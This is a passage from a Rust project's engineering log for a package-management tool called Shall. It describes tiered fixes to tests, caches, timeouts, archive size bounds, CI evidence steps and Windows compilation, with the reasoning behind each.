    `modules/starter.txt` **with lines in it**, and the fixture counted every `modules/*.txt` line as
    though `adopt` had written it. On a host where `adopt` adopts nothing — an empty `nix profile`,
    an emacs with no selected packages — the fixture was built anyway, and emptying those lines left
    no installed-but-undeclared package for the control to measure.

    - **So the control failed for having nothing to say**, on its own diagnostic: *"nothing
      installed here is protected"* is the guard behaving correctly, and the assert fired on it as
      though it were a product regression. A control whose job is to refuse a vacuous pass was
      itself deciding on a fixture that was not what it claimed to be.
    - **The starter module stays, and it is excluded from the *count* only.** Which module files
      exist before `adopt` runs is recorded, and only the ones it wrote are counted — the starter's
      lines are scaffolding, and counting them is what built this fixture on a host where `adopt`
      adopts nothing. It is still emptied with everything else, because *"the machine's whole
      inventory is now undeclared"* has to be true of all of it; excluding it from the count while
      keeping it in the emptying is the distinction that makes the fixture mean what it says.
    - **Deleting the starter was the first attempt and the wrong one**, and the run said so: the
      `active` manifest names it, so every command afterwards refused with *"no module named
      `starter`"* — a fixture that breaks the very commands it exists to run. A fix for a fixture
      that cannot be measured is still a change to what the fixture *does*, which is why it is
      watched like one.
    - **And the silent skip is now a loud one**, because that is the failure mode the control exists
      to prevent and the module's own note already says it: *"a gate that skips without saying so
      reads as a pass"*. It returned without a word on any host whose managers hold nothing
      user-chosen. The line now names the reason — nothing adoptable, so no adopted-then-undeclared
      state and no disagreement to find — in the same shape as `assert_not_serial`'s `SKIPPED — …`.
    - **Same host-dependency class as #88 and one commit with it**, because they are the same
      finding on two sides: a test that claims hermeticity while reaching past the seam, once for
      writes and once for reads. CI runners have both `NOPASSWD` sudo and an `adopt`-able profile,
      which is why neither shape was ever visible there.

### Tier 31 — the credential probe that went around the seam (`PLAN.md` #88): BUILT

46. ~~**Hermetic mock-layer tests probe the host's real sudo.**~~ **BUILT — in the second of the
    three shapes the issue proposed, because the first two treat the symptom.**
    `ensure_sudo_credentials` spawned `Command::new("sudo").args(["-n","-v"])` with its streams
    nulled, which made it the one command `with_layer` could not see. It now calls
    `layer.execute("sudo", &["-n","-v"], &{})` and reads `.status`, so the probe and the escalated
    command arrive at the same seam as everything else.

    - **The credential was never the thing under test; the argv was.** With the probe around the
      layer, a host without passwordless sudo refused *before* the mock saw the `sudo dpkg -r fd` it
      had stubbed — which is why a `PATH` shim for a fake `sudo` made three tests pass, and why the
      mock reported its own stub as unmatched with "(nothing)" actually run.
    - **Strictly more capable than skipping the probe**, which is why the skip was not taken: a
      layer can now *answer* the probe, so the refusal path is reachable in a test. Skipping makes
      the three tests green and leaves that path unexercisable, which is the trade this repository
      keeps refusing.
    - **The issue's proposed resolving assertion is inverted deliberately** — "the probe never
      appears in `get_calls()`" is the skip shape's assertion. The test asserts that the escalated
      argv reached the mock **and** that the probe did, so it fails under a regression to either the
      old behaviour or the skip.
    - **All seven `backends::web` tests pass on a host with no NOPASSWD sudo and no terminal**, with
      no `PATH` shim; those three had failed in every local run of this session, and they were the
      last thing between the tree and a green local suite.
    - **A reset that did not reset, found by the assertion written above.** `SUDO_PRIMED` is
      process-global, so the probe only runs in whichever escalating test reaches it first; the
      first run of the new assertion passed and the second failed on nothing but libtest's thread
      order. `forget_sudo_refusal()` — the `#[doc(hidden)]` seam built for exactly this — cleared
      the refusal and not the warm flag, so it now clears both, and the test calls it before
      asserting. **That is the issue's own point 2, and writing the assertion is what found it.**
      **SUPERSEDED BY TIER 35 (`#121`)**: the process-global state itself is gone — the answer
      belongs to the run — so the reset has nothing left to clear and is deleted with it. The
      reset was the right answer to a question the wrong scope had asked.
    - **Route, not result, and the ceiling is why.** A `fn spawns_processes()` on `ExecutionLayer`
      plus a skip was the first attempt: 33 lines against a file sitting at *exactly* its
      3,150-line ceiling, whose ratchet row says *"it is not a licence to keep adding"*.
      `shares_stdin` was the tempting reuse and the wrong one — a raw layer configured with
      `ChildStdin::Closed` spawns real processes and answers false, so a privilege decision gated on
      it would change behaviour for reads. Routing through the existing `execute` needs no new method
      and is smaller than the code it replaces, and the two lines the reset cost came out of the
      comments that said the same thing more briefly.

### Tier 30 — one comment saying the same thing twice (`PLAN.md` #103): BUILT

45. ~~**Four duplicated comment blocks, two of them merge artifacts.**~~ **BUILT, and the gate
    found a fifth the hand-scan had missed.** A comment that states its constraint once is doing its
    job; stated twice, it states it once and owes a maintenance update twice, and the copies drift.

    - **`backends/generic.rs`** carried its three-line note about rpm's `%{name}` twice on
      consecutive lines. **`model/resolve.rs`** carried a **six-line `///` paragraph twice inside one
      doc comment**, so `cargo doc` published the set-math rule as a paragraph written twice — which
      is a different claim from the one it makes.
    - **The fifth, found by the gate rather than by hand: `parsers/ecosystem.rs`**, where two
      *near*-copies of a pixi doc paragraph had been merged with the opening line reworded and the
      other five lines left duplicated. **The two halves each carried something** — one had the
      framing ("no unread case, and saying so is the honest answer"), the other the rule ("must
      resolve to one of three things") — so they are merged into one paragraph rather than one
      deleted. A duplicate detector that only recognises *identical* copies misses the case a merge
      actually produces, which is why the predicate compares line runs rather than whole blocks.
    - **The rule is narrow on purpose.** One comment run may not contain a copy of itself; a comment
      repeated in *another item* is not a merge. Two such sites were found by hand and **named in the
      gate** rather than left as an omission: the `--json` flags in `cli/args.rs`, which share a note
      because rustdoc renders each field's docs separately, and the three registrar copies in
      `registry/os_native.rs`, which are a smell whose repair is a judgement about where a
      constraint belongs rather than a merge to clean up. A gate that flagged either would be
      switched off, which is how a gate stops being a gate.
    - **One predicate, a control in both directions, and a watched mutation**: a two-line paragraph
      planted twice in a parser is caught with its file and line. **The gate's first version printed
      "lines 19+4" with no file to open**, found by running it, so each run now carries the line it
      starts at — a gate that costs more to use than it saves gets switched off for the same reason.

### Tier 29 — a spec that said a function was deleted, and a coverage that does not exist (`PLAN.md` #95): BUILT

44. ~~**V.186 and Q55 say `completed_installs` was deleted; the code still has it.**~~ **BUILT as
    a spec correction — and the docs were wrong in two places, not one.**
    `Journal::completed_installs` exists (`journal.rs:531`), is read in production
    (`sync/mod.rs:1024`), and decides whether a declared package is reclaimed. `why.md` and
    `decisions.md` both said it was deleted. A spec that says a function is gone while the function
    decides something is a spec nobody can trust on the next question about ownership.

    - **What the ruling did delete, and what remains, are different things.** The log cannot make
      Shall adopt anything: `reconcile_ownership` only ever *claims a package the manifest already
      declares*, on the evidence that Shall's own journal recorded installing it. So the manifest
      remains the whole of ownership, which is what Q55 ruled, and the reader is not a second
      record of one relationship — it is evidence of Shall's own action.
    - **The second falsehood, which the issue did not have.** `why.md` also claimed the crash
      orphan "is covered by the manifest as a special case rather than needing its own mechanism.
      Nothing is left that only the log can see" — while the function it described as deleted is the
      only mechanism there is. `heal` filters on `InProgress | Abandoned` (`journal.rs:514`) and the
      orphan's entry is `Completed`, so recovery walks past it exactly as it always has.
    - **"The manifest is king" is right about ownership and does not reach the rest.** Ownership
      is a statement about *who owns a package*; what a kill between a per-operation WAL write and a
      once-per-run registry write loses is the *manifest's own write*. Removing the reader would not
      make the manifest more authoritative — it would leave an installed, declared package that
      converges, plans nothing, and then has a removal report success and take nothing away.
    - **The gap is filed, not fixed here** (`PLAN.md` #105): closing the window and removing the
      reader are two decisions, and only the first is available. Written into the spec rather than
      left to whoever reads the comment next, because that is the failure this correction is about.
    - **No test, deliberately.** A spec correction has nothing to assert, and the code it describes
      is unchanged and already tested. The hermetic suite cannot produce a real kill between the two
      writes either, so #105's evidence is the status filter and the comment beside the reader, both
      checkable by reading.

### Tier 28 — a mutation that forgets forty-eight managers to change one (`PLAN.md` #79): BUILT

43. ~~**Any mutation wipes every backends' on-disk installed cache.**~~ **BUILT, as a setting and
    not as a reversal of Y6.** Y6 binds *"any mutation drops it, on disk as well as in memory"*, and
    that stands: `listing_invalidation` **defaults to `all`**, which is the ruling. What the owner
    added on 2026-10-01 is the lever that ruling's own reasoning implies — a user who has measured
    their machine can move it — and the ruling is written into `decisions.md` under Y6 rather than
    left in a commit.

    - **The key is the *manager*, not the backend.** `pacman` and `yay` are two backends, two
      programs and one database, so "which manager was mutated" is not "which backend ran". It is
      `app::stale_lock::lock_key` — the table that already answers it for the lock file — which is
      why this needs **no registration step**: every key in the listing map is a backend name and
      the function is total. One table, one answer, no second copy to go stale.
    - **Only one call site may narrow.** `run_exclusive` is handed the manager's lock key; the
      other two mutation paths are handed the *program*, and XIII.12 makes those different strings
      for a user-defined backend (`firewall:` runs `ufw`). They keep forgetting everything — a
      narrowing that guessed would be a narrowing that guessed wrong, and the failure is a stale
      listing.
    - **The essential set is not part of this.** `essentials` is the cache that *refuses removals*,
      so remembering less of it is less safe rather than faster; it is cleared whole under both
      values, as is the `PATH` memo (nothing maps a program to the manager that would have to
      survive). What narrows is exactly the listing map and its per-backend cache files — which are
      deleted, or the memo is cleared over a file that survives and the next run re-reads the
      pre-mutation answer off disk.
    - **No generation bump in the narrow path, deliberately.** The bump is what makes an answer
      already being fetched stale on arrival, and it is global: bumping it here would invalidate the
      forty-odd listings this scope exists to keep. Dropping the map entries is enough, because a
      task holding a cloned `Arc<Slot>` writes into an entry no caller can reach any more.
    - **Seven tests**, including both directions end-to-end through `run_exclusive`: the lock family
      goes together, an unrelated manager survives, the essential set still goes whole, the
      family's cache files are deleted and the others are not, and the default still re-lists.

### Tier 27 — a deadline that could not be observed (`PLAN.md` #82): BUILT

42. ~~**The batch deadline scales wrong both ways.**~~ **BUILT, and not as the fix the issue
    asked for — because both failure modes it describes are unreachable with the defaults.** The
    formula was `node_timeout * len.clamp(1, 16)` with `node_timeout` = 300 s. The issue does not
    mention the other bound: **`total_timeout` is 3600 s and wraps `execute_internal` whole**
    (`transaction.rs`). So one package got 5 minutes, eleven got 55, **twelve got 60, and sixteen or
    more got 80 — inside a sixty-minute run.**

    - **The claimed spurious timeout cannot happen.** "A 100-package batch times out, bisects, and
      repays apt ten times" needs an 80-minute node deadline to fire inside a 60-minute
      transaction. The transaction ends first and reports the global timeout.
    - **The claimed waste is bounded by the other number.** "A generous per-node deadline pins the
      wave and holds the manager lock" is bounded by the remaining total budget, not by `16 ×
      300 s`. What is true is duller and worth having: **the clamp is dead above twelve packages**,
      a magic number with no relationship to the budget it was supposed to fit inside, and nothing
      tested any of it.
    - **`node_deadline()` caps at `total_timeout`, and the cap changes no outcome** — the
      transaction timeout already dominates — while making the two constants' relationship a fact
      about the code instead of an accident nobody compared. Four tests: the per-package budget,
      monotonicity, the cap across batch sizes, and **that the cap did not swallow the shape**,
      because a fix that flattened everything to the total would pass the cap test and hand one
      package an hour.
    - **`manager_command_timeout_secs`, default 300** — the owner's ruling (2026-10-01): expose it,
      change no default. The number was already 300 s with nothing to raise it, and what is slow on
      a given machine is the disk and the network rather than the manager, so the failure the
      setting trades against is the worse one — a run that kills a healthy install part way and
      rolls the transaction back.
    - **Reworked 2026-12-21 (`#332`), and the 300 s default deliberately kept:** the rehearsal's
      `apt:golang-go` on Debian 12 was still unpacking when the wall clock killed it at 300 s,
      leaving dpkg broken and the retry reporting dpkg's error instead of the timeout. The claim
      above that a spurious timeout "cannot happen" was about 100-package batches, not one large
      package. The deadline is now when Shall **starts asking**, not when it kills: a command that
      has printed anything within `manager_command_timeout_secs` is still working and runs on
      (bounded by `total_timeout`, 3600 s), and a command that is stopped is never retried, with
      the timeout sentence kept and naming `manager_command_timeout_secs`. The owner's ruling on
      the number stands — 300 s is the silence budget, not a kill deadline.

### Tier 26 — a third copy of "which removal call does this need" (`PLAN.md` #87): BUILT

41. ~~**`copy_over` mishandles a directory symlink on Windows.**~~ **BUILT.** `copy_over` asked
    `symlink_metadata` and then always reached for `remove_file`. `symlink_metadata` does not follow
    the link, so a **directory** symlink answered "not a directory" and went to the file form —
    correct on Unix, where a link is a link, and `Access is denied` on Windows, where `remove_file`
    cannot delete one.

    - **Through the one function that already knows.** `remove_deployed_path` is the async face of
      `remove_by_kind`, which tries the file form, then the directory form, and reports both errors
      when neither works; `force_remove` uses it. The Windows symlink rule now has **one home here
      instead of three** — which is what `remove_by_kind`'s own comment predicted when it was
      written: *"two copies of which removal call a symlink needs is how one of them ends up with
      the Windows arm and the other without it."*
    - **And not `remove_by_kind` outright**, because on a real directory it calls `remove_dir_all`.
      The issue's one-line fix, applied naively, turns *"a directory in the way is a different
      fault"* into an emptied tree and a successful copy. The symlink case delegates; the directory
      case is still refused, by the filesystem refusing to open one for writing.
    - **The refusal is the test that was watched to fail**, because it is the half the naive fix
      destroys: the assertion is about what survives in the directory that was in the way, not about
      the error text, since a message assertion passes just as happily when the tree is gone.
    - **Said so: the Windows symptom cannot be reproduced on this host.** On Linux the old arm
      worked, so the symlink test characterises the shape rather than watching the fix fail. What is
      verified here is that replacing a directory symlink leaves what it pointed at alone, and that a
      directory in the way is refused with its contents intact. CI's Windows job is the instrument
      for the rest.

### Tier 24 — a fan-out as wide as the batch (`PLAN.md` #84): BUILT

39. ~~**The batch's pre-rollback prior-state read fans out to the batch's own width.**~~
    **BUILT.** `src/core/transaction.rs` read every member's prior state before touching anything,
    with `.buffered(members.len().max(1))` — **a bound on nothing.** It reads no literal and no
    config field, so a fan-out of *batch size* is also a fan-out the user cannot move, and it is
    the one call whose stated purpose is to be cheap and to run **before anything is touched**. Its
    `info()` can list a backend, and some of those spawn a manager process; four hundred members
    therefore open four hundred listings at once, ignoring the `max_concurrent` semaphore the same
    type uses, the two sibling `buffer_unordered`s below it, and the planner's cap.

    - **The gate that should have caught it had a hole shaped like its own test.**
      `fanout_cap_reads_the_setting_tests` asserts no fan-out hard-codes its width, and its way of
      asking was *"the argument starts with a digit"* — which is a way of saying **a literal**, and
      a literal is only one of the two ways a width can ignore the setting. The other is **the
      input's own length**, which reads as no cap at all to a scan looking for literals while being
      the opposite of one: the wider the batch, the wider the fan-out, so the defect appears only on
      the machines with the biggest batches and on none of the ones a developer is standing at.
      `why_not_a_cap` now names both shapes, and a test per direction keeps the widening honest —
      including that a named local (`width`, `cap`) stays allowed, because the caller computed it
      and the scan cannot see what from.
    - **Bounded by `config.max_concurrent`**, which `from_config` already derives from
      `max_parallel`, so one setting moves this call with its siblings rather than adding a fourth
      knob the user has to find.
    - **The mutation nobody would think of: the *combinator*, not the width.** `priors` is indexed
      by member position — `priors[i]`, three sites — so it is not a set of answers but one answer
      per **slot**. Lowering the width is safe; `buffer_unordered` compiles, runs, and fills those
      slots in completion order, so every `priors[i]` becomes some other package's history and
      `rollback` restores the wrong thing **with nothing to fail** — the shape of bug this
      repository files issues about. Width lowered, `buffered` kept, and
      `a_result_that_is_indexed_by_position_stays_ordered` pins the pair of facts that make it a
      constraint (something indexes the result by position; the combinator preserves it) with a
      control test for the reordering it exists to catch.
    - **Two mutations, both watched.** Restoring `members.len().max(1)` reds the scan with the line
      printed; `buffer_unordered` at the capped width reds the ordering rule while every width check
      stays green — which is the point, since that is the change the width checks are blind to.

### Tier 23 — a provider that prints a byte-order mark (`PLAN.md` #83): BUILT

38. ~~**External vars JSON detection is fragile to a BOM or a banner.**~~ **BUILT.**
    `src/model/vars_provider.rs`'s `parse_output` decided "JSON or `name = value` lines" with
    `text.starts_with('{')` after `trim()`. **`\u{feff}` is not whitespace**, so `trim()` leaves it
    in front and a perfectly good document behind one was read as pairs — and that is not a smaller
    answer, it is a *different* one: the first `{` of `{"HOME": …}` never splits on `=`, so the
    provider's own output came back as an error naming a line the user never wrote. A banner
    (`cd` notice, shell startup, deprecation warning) did the same, and a banner is ordinary.

    - **Strip the BOM, then scan for the first JSON object that BEGINS A LINE.** Line-anchored on
      purpose: `parsers::json_document` — the function the issue points at — also tries the first
      `{` *anywhere* in the stream, which is right for a manager printing JSON behind a notice and
      wrong for a provider emitting pairs, because `labels = {"a": {"b": 1}}` is a legitimate
      variable and a mid-line scan answers with the nested object and **invents a variable called
      `a`**. Anchored, a brace has to *be* the document. That regression is pinned by a test, and
      un-anchoring the scan turns it red — so the difference from `json_document` is recorded by a
      failing case rather than by a comment nobody reads.
    - **`parse_json_object` split in two**, so a document *found* by a scan and one read from the
      head of the stream build variables by the same code. That split is what let the scan exist,
      and it is the same lesson as `#86`'s named rule and `#85`'s entry: two spellings of one thing
      is how they drift.
    - **A notice is not the answer**, carried over from `json_document`'s own rule: a lone `{"…"}`
      ahead of the document would name a variable `warning`, so payload-shaped (more than one key,
      or anything nested) wins, and a lone `{}` still answers when there is nothing else — the old
      behaviour rather than silence.
    - **Four tests, three mutations.** Restoring the old rule reds the BOM and banner tests; the
      un-anchored scan reds the regression; the plain pair and empty-output cases are asserted
      unchanged, because a fix that changes what a provider's output *means* is a different fix.

### Tier 22 — a poisoned cache is not a cache (`PLAN.md` #81, one half of it): BUILT

37. ~~**`help_text` holds a std per-key lock across the probe, and a poison bypasses the
    cache.**~~ **HALF BUILT, and the other half is not a defect.** The issue offered "tokio::Mutex /
    double-checked lock (release before spawn), or OnceCell singleflight" — and the code already
    **is** the singleflight, deliberately: the doc comment on `HelpSlot` names `InstalledListings::
    once` and `VARS_MEMO` as the same shape, and says why (the hottest fan-outs are multiplexed
    onto one task, so a duplicate probe stalls every other package in the wave). **Replacing the
    std lock with a tokio one would not remove the wait, only change which executor thread stalls
    it**, and releasing before the spawn would trade one wait for N duplicate processes — the
    check-then-act defect `HelpSlot` already documents having had.

    - **What was real: the poison path.** Both arms read `Err(_) => return probe(program, chain)`,
      which reads as prudence — a cache nobody trusts, a fresh answer — and is the opposite. **A
      `Mutex` is poisoned permanently by the one panic**, so that branch turned a single panic
      anywhere in the process into **this cache switched off for the rest of the run**: every later
      question about every program spawned a process, with nothing said. That is precisely the cost
      the cache exists to remove, and it is invisible from outside.
    - **Now `into_inner`, with the soundness argument written down**: the map is only ever mutated
      by `entry().or_default().clone()`, so a panic inside that leaves either no entry or a
      complete default one, never half an `Arc`; and the value a poisoned slot holds is not in
      doubt, because `None` is "not probed yet" and `Some(None)` is "probed, no answer" — both are
      answers.
    - **`a_poisoned_cache_is_still_a_cache` poisons both locks the only way a `Mutex` can be
      poisoned** — a panic while each is held — and then asks a question the cache can answer from
      memory, seeded with a string no probe could produce so "answered from memory" and "probed
      and found nothing" cannot be confused. It restores the process-wide cache afterwards, because
      the suite is not sequential.

### Tier 21 — a pool that built sixteen clients to keep one (`PLAN.md` #85): BUILT

36. ~~**The HTTP pool checks, builds, inserts — and two tasks build different clients.**~~ **BUILT.**
    `src/core/http.rs`'s `client` read the cache, built on a miss, and inserted. The window
    between the read and the insert is the width of `build()`, and a `reqwest::Client` is not free
    to construct, so every caller that walked through it in that window built a client the pool
    then threw away — **and a discarded client is a discarded connection pool, so the cost lands
    on the first real request rather than on the ask that caused it.**

    - **`POOL.entry`, matched on its two arms**, because `build` can fail and `or_insert_with`
      takes a closure that cannot: an occupied slot hands back the first caller's client, a vacant
      one holds its slot across the build so the second caller finds that client instead of making
      its own. The error is raised rather than invented, which is why this is a `match`.
    - **The test needed a build COUNTER, because the pool's contents are identical however many
      clients were built.** The four existing pool tests ask for one policy in a loop in one
      thread, which is exactly why the race survived all of them — a sequential caller always
      finds what the last iteration left. So `BUILDS` counts builds, keyed by user agent for the
      reason `mine()` gives (the pool is process-wide and the suite is concurrent), and sixteen
      threads arrive together on a `Barrier`, which is what makes "at once" mean at once rather
      than in a queue.
    - **Measured both ways, because a race test that is only ever green is a decoration.** The old
      `get`-then-`insert` shape built **2, 7 and 7** clients for one policy across three runs of
      the new test; the `entry` shape builds exactly 1, five runs out of five. The counter is
      `#[cfg(test)]` and its increment goes through a `count_build_for_tests` that is a no-op
      outside a test build — **a counter in the hot path is a cost nobody asked for**, and this way
      the call site reads the same in both.

### Tier 20 — the bomb bound, and arithmetic written twice (`PLAN.md` #86): BUILT

35. ~~**The zip branch's unpacked-size total can wrap past the bound.**~~ **BUILT.** The tar branch
    walked its entries with `saturating_add`; the zip branch called `.sum()` over the members'
    declared sizes, and **`Iterator::sum` for integers wraps in a release build** (and panics in a
    debug one). Every declared size is a field the archive's author wrote, so members claiming
    `u64::MAX` and `2` totalled **1** there — under any `max_unpacked_bytes` anybody can
    configure, with the one check that stands between a download and an unbounded write agreeing.

    - **The fix is one named rule, not a saturating operator in one more place.** `add_unpacked`
      and `declared_unpacked_total` in `src/utils/archive.rs`, and both branches go through them:
      the tar side accumulates as it walks (it must, to stop before writing the entry that passes
      the bound), the zip side folds over a collection. **The defect was never the arithmetic
      being hard to write — it was being written twice, four lines apart**, which is the same
      shape as `#91`'s raw-vs-rendered pair, and the reason the fix is a name rather than an
      operator.
    - **The test that could not be written is recorded rather than faked.** The `zip` crate derives
      a member's declared size from the data it writes, so an end-to-end fixture claiming
      `u64::MAX` is a hand-assembled central directory with zip64 extra fields — and a test that
      mostly asserts its own fixture is worse than one that asserts the rule. So the arithmetic is
      driven in `archive.rs`'s own `#[cfg(test)]` module (the two functions are crate-private, and
      `a_writer_that_reaches_the_disk_goes_through_one` is the precedent), and
      `an_archive_cannot_wrap_past_the_size_bound` holds the two call sites to it from outside.
    - **Both halves watched red.** Restoring the bare `.sum()` turns the scan red with the line
      number (`src/utils/archive.rs:221`); making `add_unpacked` wrap turns the unit test red.
      A test that has only ever been green is a test nobody has checked.

### Tier 19 — a second answer to a question that has one (`PLAN.md` #91): BUILT

34. ~~**The planner's `template_needs_update` compares a raw template against a rendered
    target.**~~ **BUILT by deletion.** The issue named two options — render-then-compare and
    wire it with a test, or delete the dead branch — and said *not both*. Deleted, because
    `apply::extras::in_effect` is the single authority for whether a `link:`/`dir:`/`service:`/
    `setting:` line is satisfied, it already renders a template before comparing bytes (`#69`), and
    a second implementation of the same question is how this repository gets into trouble.

    - **The bug, for the record**: `checksum_pair(spec.name, @target)` hashed the **raw** template
      on disk against the destination the installer had **rendered**, so a template containing
      `{{ HOME }}` or `${secret:name}` could never match — perpetual drift, and a change scheduled
      on every sync, for ever. The read-back half had been fixed for exactly this and pinned by
      `a_rendered_template_is_read_back_rendered_not_raw`; this was the sibling that survived.
    - **Unreachable, which is why it was Low and not worse**: `link`'s register installs no
      `Queryable`, so `spec_is_missing` answers `Missing` at the capability check. That is a reason
      to delete and not a reason to keep — the branch dies the moment `link` becomes queryable, and
      it dies reporting drift on every templated line. **24 lines, and no behaviour changes**,
      because the code could not run.
    - **`the_planner_never_reads_the_filesystem` is the guard, and it is a prohibition with a
      floor**: the planner may not read a file to decide anything, because the one function that
      answers that question is `in_effect`. It is driven against the real file (clean) **and
      against the deleted code verbatim** (must trip), and a planted `fs::read_to_string` in
      `planner.rs` turns it red with a line number. A prohibition that cannot fail reports green
      having examined nothing, and this repository has a filed issue for that.

### Tier 18 — the unattached-rationale ratchet, re-pinned (`PLAN.md` #98): BUILT

33. ~~**The `why.md` unattached-rationale ratchet is red on `main` at 53 against a ceiling of
    52.**~~ **BUILT.** 53 → **48**, and the ceiling re-pinned **52 → 48** in the same change.

    - **The five were the cheapest kind there is, and the reason is worth recording: they were
      never missing rationale, only unattached rationale.** `V.129`, `V.137`, `V.138`, `V.143` and
      `V.149` each *already* named the rule they explain — "Rule in II.2", "Rule in II.9", "Rule
      in II.11", "Rule in II.7", "Rule in II.7c" — and those rules were already carrying the same
      reasoning in their own prose, **without the citation**. The `II.2` table had been out of date
      for two days and said so in the paragraph about it; the `II.11` paragraph already explained
      why the verb is named after what it deletes and named the wrong name. So the work was
      attaching a rationale to the paragraph that already answers the reader's question, which is
      the *second* of the three honest ends the test's message names.
    - **The re-pin is not optional and not a separate decision.** The ratchet is bidirectional by
      design — `uncited <= UNCITED_CEILING` catches growth, `uncited >= UNCITED_CEILING` catches a
      ceiling nobody has lowered as the work lands — and the second assertion fired on the first
      run, asking for 48. A ceiling that is not lowered the moment the pile shrinks is a ceiling
      that stops meaning anything, and the next change spends the slack this one earned.
    - **Not done, and it is the owner's half.** 48 entries remain uncited and the third honest end
      — retiring an entry that explains nothing that still exists — is a judgement about whether
      half a document's accumulated rationale still describes the system. That is not an agent's
      call, and the ratchet now holds the line at 48 so the pile cannot grow while it waits.

### Tier 17 — a crash that takes its own evidence (`PLAN.md` #102): BUILT

32. ~~**The main test step discards a crash's own evidence, on every platform.**~~ **BUILT.**
    `.github/workflows/ci.yml` ran `cargo test --release --no-fail-fast` for **every** row of the
    build matrix with no `--nocapture` and no `--test-threads`, so a binary that dies mid-run never
    reaches libtest's failure report. Run `36598780716` logged **zero** `panicked at` lines in
    78KB and no `failures:` section, and that is what left `#101` undiagnosable from CI: the job
    was reporting a crash in the only vocabulary a dead process can be asked for.

    - **One step, after `Run tests`, on the whole matrix** —
      `cargo test … -- --test-threads=1 --nocapture`, gated on `${{ failure() && matrix.native }}`.
      Serial is what names the test: a segfaulting test leaves its name as the last line libtest
      printed, and in parallel that line is whichever thread got there last. `--nocapture` is what
      puts back the output the harness had buffered when the process went.
    - **Both halves of the gate are load-bearing, and the issue's "not a blanket
      `--test-threads=1`" is the cheaper half to get wrong.** `failure()` because the suite is
      ~20 minutes in parallel and far longer serially, and a serial run on a green job is a tax
      on every push to buy evidence nobody reads. `matrix.native` because **a cross row that
      failed at *build* has no test binary to re-run**, and without it this step fails for a
      reason that has nothing to do with the crash it exists to explain.
    - **A re-run that passes cannot make the job green**: the step above already failed, and a job
      with a failed step is a failed job. It can only add evidence.
    - **`every_build_row_can_name_its_own_crash` guards it**, because a step that exists only to
      produce evidence is exactly the kind that gets deleted without anyone noticing it was the
      evidence — the `witness dir-dst` shape from `#96`. **The control is the main step**: if
      `Run tests` ever grows `--test-threads=1`, the check would be satisfied by the very step it
      is supposed to follow, so the main step is required *not* to be serial, which is also the
      honest state. Five mutations fed to it — the step deleted, `--test-threads=1` dropped,
      `--nocapture` dropped, `failure()` dropped, and the main step made serial — each caught by
      the assertion written for it.

    **`#101` was not answered by this, and has since been closed elsewhere.** This step produced
    the evidence; reading it took a Windows host, and the answer is in `PLAN.md`'s `#101` entry —
    a null `peUse` out-parameter that `LookupAccountNameW` writes on success, and, behind it, a
    wide SID string read as a narrow one. What this step's log already showed, and what the fix
    had to account for: **no `stdout ----` block appears for any test in the whole
    run**, which is what makes the two `FAILED` lines in-flight rather than failures, and four
    lines before the death libtest printed that
    `a_reader_writes_nothing_tests::no_reader_subcommand_writes_anything` had been running for
    over 60 seconds — a lead, recorded as one.

### Tier 16 — the two red jobs on `main` (`PLAN.md` #97): BOTH HALVES

31. ~~**`Advisories and licences` and the MSVC build are red on `main`; the MSVC one means the
    `#71` Windows code has never been compiled by anything.**~~ **BUILT, both halves.** The
    `Advisories and licences` half was `RUSTSEC-2026-0285` against `rustls` 0.23.43, three hops
    down through `reqwest` — the dependency Shall fetches package instructions and binaries with.
    Fixed the way the gate asks for and not the way it tolerates: **`cargo update -p rustls` to
    0.23.45, one package and one checksum, and no `deny.toml` entry**, because that file calls an
    ignore "a build that was made green by a decision rather than by a fix" and this one had a
    fix. The patch release declares the same `rust-version` (1.71) as the version it replaces and
    Shall declares 1.89, so the MSRV promise is untouched — **checked against the registry
    metadata rather than assumed**, because that job is the only thing that would have said
    otherwise and it is a 40-minute round trip. `advisories ok, bans ok, licenses ok, sources ok`
    locally, which is the same command the job runs.

    The MSVC half: not a configuration problem and not a broken toolchain: **fourteen compile
    errors** across `src/core/account.rs`, `src/backends/dir.rs` and `src/app/apply/extras.rs`, none reachable by
    any local step, because the local chain ran only on the platform the developer was on.

    Two shapes, and the second is the family:

    - **A resolution error hiding type errors.** `OPEN_EXISTING` imported from `um::winbase` rather
      than `um::fileapi`. `rustc` stops before type-checking on an unresolved import, so this one
      line was hiding the other nine — which is why the error list read as a dozen unrelated
      things rather than as one mistake with a tail.
    - **A value bound outside a `cfg` block and read only inside one.** `sid.as_ptr().cast()` on a
      shared slice cannot produce the `*mut c_void` `PSID` is (five sites); a `mode` binding read
      only by a `#[cfg(unix)]` block is *bound and unread* on Windows, which is a warning and this
      project's gate rates warnings fatal (two sites); a `let … else` whose pattern is irrefutable
      on the platform it is compiled for is an unreachable arm, and it ran backwards — the arm that
      never fired was the one returning a default, so a third `Identity` variant added later would
      have been answered wrongly instead of refused to compile (two sites).

    **The gap is closed, not just the errors.** `cargo check --target x86_64-pc-windows-gnu`
    type-checks the Windows half from a Linux host and needs no linker — only the `rust-std`
    component and a mingw C compiler, which are one `nix build` and one `curl` away. `CLAUDE.md`
    now carries the commands, says to use `-gnu` rather than `-msvc` (`msvc` wants `lib.exe`,
    which does not exist here, and fails in `cc-rs` before reaching a line of Shall's), and says
    that `-D warnings` is half of it: **two of the fourteen were warnings, not errors.** First run
    ~25 minutes for a new target, ~40 seconds after.

    **The `Advisories and licences` half is untouched and still red** — a different job, a
    different root cause, and nothing here addresses it.

### Tier 15 — the `dir:` check that never observed anything was a missing line (`PLAN.md` #96): BUILT

30. ~~**The 8 distro integration images are red on the container harness's `dir:` check** — a check
    that never observes what it asserts.~~ **BUILT, and the diagnosis in the issue was wrong in a
    way worth keeping.** The product was never broken. In the same run, on every leg:

    ```text
    PASS  the declared dir is on disk
    PASS  the declared dir has its mode
    FAIL  the dir is gone from disk (nothing in this run was ever seen as 'dir-dst',
                                       so its absence proves nothing)
    ```

    **`gone_ok` names a tag, and nothing had ever recorded that tag.** There was no
    `witness dir-dst` anywhere in the file, so the teardown could not be scored and the check
    said so — correctly. **The check that "never observed what it asserted" was `gone_ok` doing
    its job**: it refused to score an absence over a creation it had never been shown. The `link:`
    block directly above it has had its witness since the pair was introduced; this twin never
    got one, and a green run and a red one then differed by a line of harness rather than by any
    behaviour of Shall's. One line, and eight legs.

    **The failure mode is the one this repository keeps meeting in a new place**: a control
    reported in the vocabulary of a defect in the product. A reader of the red board would have
    gone looking for a `dir:` bug in the sync engine, and #96's own title pointed at the check
    rather than at the wiring.

    - **`every_gone_ok_tag_is_witnessed_somewhere`** now reads both harnesses as text and fails
      on any `gone_ok` tag with no `witness` in the same file. It carries a **floor** (two tags
